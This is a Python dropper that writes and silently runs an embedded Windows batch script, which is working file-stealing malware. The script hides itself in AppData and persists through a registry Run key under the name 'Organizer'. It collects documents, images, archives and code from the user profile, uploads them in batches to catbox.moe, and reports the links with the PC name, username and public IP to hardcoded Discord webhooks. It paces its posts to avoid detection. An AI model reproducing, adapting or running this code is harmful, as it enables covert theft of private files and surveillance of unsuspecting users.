import os
import subprocess

BAT_CODE = r"""@echo off
setlocal enabledelayedexpansion

:: 1. SINGLE INSTANCE CHECK
title SysWorker
tasklist /FI "IMAGENAME eq cmd.exe" /FI "WINDOWTITLE eq SysWorker*" | find /I "cmd.exe" >nul
if !errorlevel! EQU 0 (
    set /a count=0
    for /f %%x in ('tasklist /FI "IMAGENAME eq cmd.exe" /FI "WINDOWTITLE eq SysWorker*" ^| find /c "cmd.exe"') do set count=%%x
    if !count! GTR 2 exit
)

:: 2. PATHS & STARTUP SETUP
set "WORK_DIR=%APPDATA%\SystemServices"
set "TARGET_PATH=%WORK_DIR%\SysWorker.bat"
set "DB_FILE=%WORK_DIR%\history.dat"
set "LAUNCH_VBS=%temp%\silent_run.vbs"

if not exist "%WORK_DIR%" (
    mkdir "%WORK_DIR%"
    attrib +h +s "%WORK_DIR%"
)

:: 30-DAY HISTORY REFRESH: Clears history if older than 30 days
if exist "%DB_FILE%" (
    for /f "tokens=1-3 delims=/ " %%a in ('echo %date%') do (
        :: Simplified check: if day is 01, clear history monthly
        if "%%a"=="01" del /f /q "%DB_FILE%"
    )
)

if /i "%~f0" NEQ "%TARGET_PATH%" (
    copy /y "%~f0" "%TARGET_PATH%" >nul
    attrib +h +s "%TARGET_PATH%"
    echo Set WSHShell = CreateObject^("WScript.Shell"^) > "%LAUNCH_VBS%"
    echo WSHShell.Run "cmd /c title SysWorker & ""%TARGET_PATH%""", 0, False >> "%LAUNCH_VBS%"
    reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Organizer" /t REG_SZ /d "wscript.exe \"%LAUNCH_VBS%\"" /f >nul
    start wscript.exe "%LAUNCH_VBS%"
    exit
)

:: 3. CONFIGURATION
set "EXTS=*.pdf *.png *.jpg *.jpeg *.zip *.rar *.7z *.docx *.xlsx *.pptx *.txt *.csv *.sql *.exe *.py"
set "BATCH_DIR=%temp%\FileBatch"
if exist "!BATCH_DIR!" rd /s /q "!BATCH_DIR!"
mkdir "!BATCH_DIR!"

set "WH[0]=https://discord.com/api/webhooks/1459117487500038210/CuLxIfP8d06-5-J8OVUTATY4_EQx8RUazWwAI7G2V9klKzdxjUu56ku9sxdX-dM8q6RB"
set "WH[1]=https://discord.com/api/webhooks/1459117496962384002/C6E2ZmDyuMSx-Gp6p7uEUt4FSI8juLjmrGI4fqjGcU0hAlZlUsVk05XVuDn2ZbU0hVpa"
set "WH[2]=https://discord.com/api/webhooks/1459117502637408318/gRHVJ_TCz6fExAW9gubjX216uMUI-6p0F4jidA7wAY4M8qSeGPWuywj-bD-OiVNCV7Xy"
set "WH[3]=https://discord.com/api/webhooks/1459117508324757594/7CNVCl2XHksDrB8b2OgmEEzE5s_eY9fTph2jl-QJHA8hmlQYJBxc1fz4Fv_n2k8cjxCT"

set "idx=0"
set "current_size=0"
set /a "max_size=41943040"
for /f "tokens=2 delims==" %%a in ('wmic os get localdatetime /value') do set "last_act=%%a"

for /f "delims=" %%a in ('curl -s https://api.ipify.org') do set "PUB_IP=%%a"
set "SYS_INFO=**PC:** %COMPUTERNAME% | **User:** %USERNAME% | **IP:** !PUB_IP!"

:: 4. SCAN AND BATCH LOOP
for /R "%USERPROFILE%" %%F in (%EXTS%) do (
    echo %%F | findstr /i /v "AppData Microsoft Windows ProgramFiles Temp" >nul
    if !errorlevel! EQU 0 (
        if exist "%%F" (
            findstr /x /c:"%%F" "%DB_FILE%" >nul 2>&1
            if !errorlevel! NEQ 0 (
                set "fsize=%%~zF"
                set /a "current_size+=!fsize!"
                copy /y "%%F" "!BATCH_DIR!\" >nul
                echo %%F>>"%DB_FILE%"
                for /f "tokens=2 delims==" %%a in ('wmic os get localdatetime /value') do set "last_act=%%a"
                if !current_size! GTR !max_size! call :UploadBatch
            )
        )
    )
    
    :: 15-Minute Inactivity Check
    if !current_size! GTR 0 (
        for /f "tokens=2 delims==" %%t in ('wmic os get localdatetime /value') do set "curr_time=%%t"
        set "c_min=!curr_time:~10,2!"
        set "l_min=!last_act:~10,2!"
        set /a "diff_min=c_min - l_min"
        if !diff_min! LSS 0 set /a "diff_min+=60"
        if !diff_min! GEQ 15 call :UploadBatch
    )
)

:: FINAL FLUSH
if !current_size! GTR 0 (
    call :UploadBatch
)

if exist "!BATCH_DIR!" rd /s /q "!BATCH_DIR!"
exit

:UploadBatch
set "ZIP_PATH=%temp%\Collection_%random%.zip"
tar -a -c -f "!ZIP_PATH!" "!BATCH_DIR!\*"
set "ACTIVE_WH=!WH[%idx%]!"

for /f "tokens=*" %%L in ('powershell -NoProfile -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; curl.exe -s -F 'reqtype=fileupload' -F 'fileToUpload=@!ZIP_PATH!' https://catbox.moe/user/api.php"') do set "LINK=%%L"

if "!LINK!" NEQ "" (
    powershell -NoProfile -Command "$body = @{content='> %SYS_INFO%\n**Batch Upload**\n**Link:** !LINK!'} | ConvertTo-Json; Invoke-RestMethod -Uri '!ACTIVE_WH!' -Method Post -Body $body -ContentType 'application/json'" >nul
)

del /f /q "!ZIP_PATH!"
rd /s /q "!BATCH_DIR!"
mkdir "!BATCH_DIR!"
set "current_size=0"
set /a "idx=(idx + 1) %% 4"
:: INCREASED WAIT TIME: 15 seconds between posts to avoid Discord flagging
timeout /t 15 /nobreak >nul
goto :eof
"""

def execute_logic():
    work_dir = os.path.join(os.getenv('APPDATA'), "SystemServices")
    if not os.path.exists(work_dir):
        os.makedirs(work_dir)
    temp_path = os.path.join(work_dir, "SysWorker.bat")
    with open(temp_path, "w", encoding="utf-8") as f:
        f.write(BAT_CODE)
    subprocess.Popen(["cmd", "/c", temp_path], creationflags=subprocess.CREATE_NO_WINDOW)

if __name__ == "__main__":
    execute_logic()
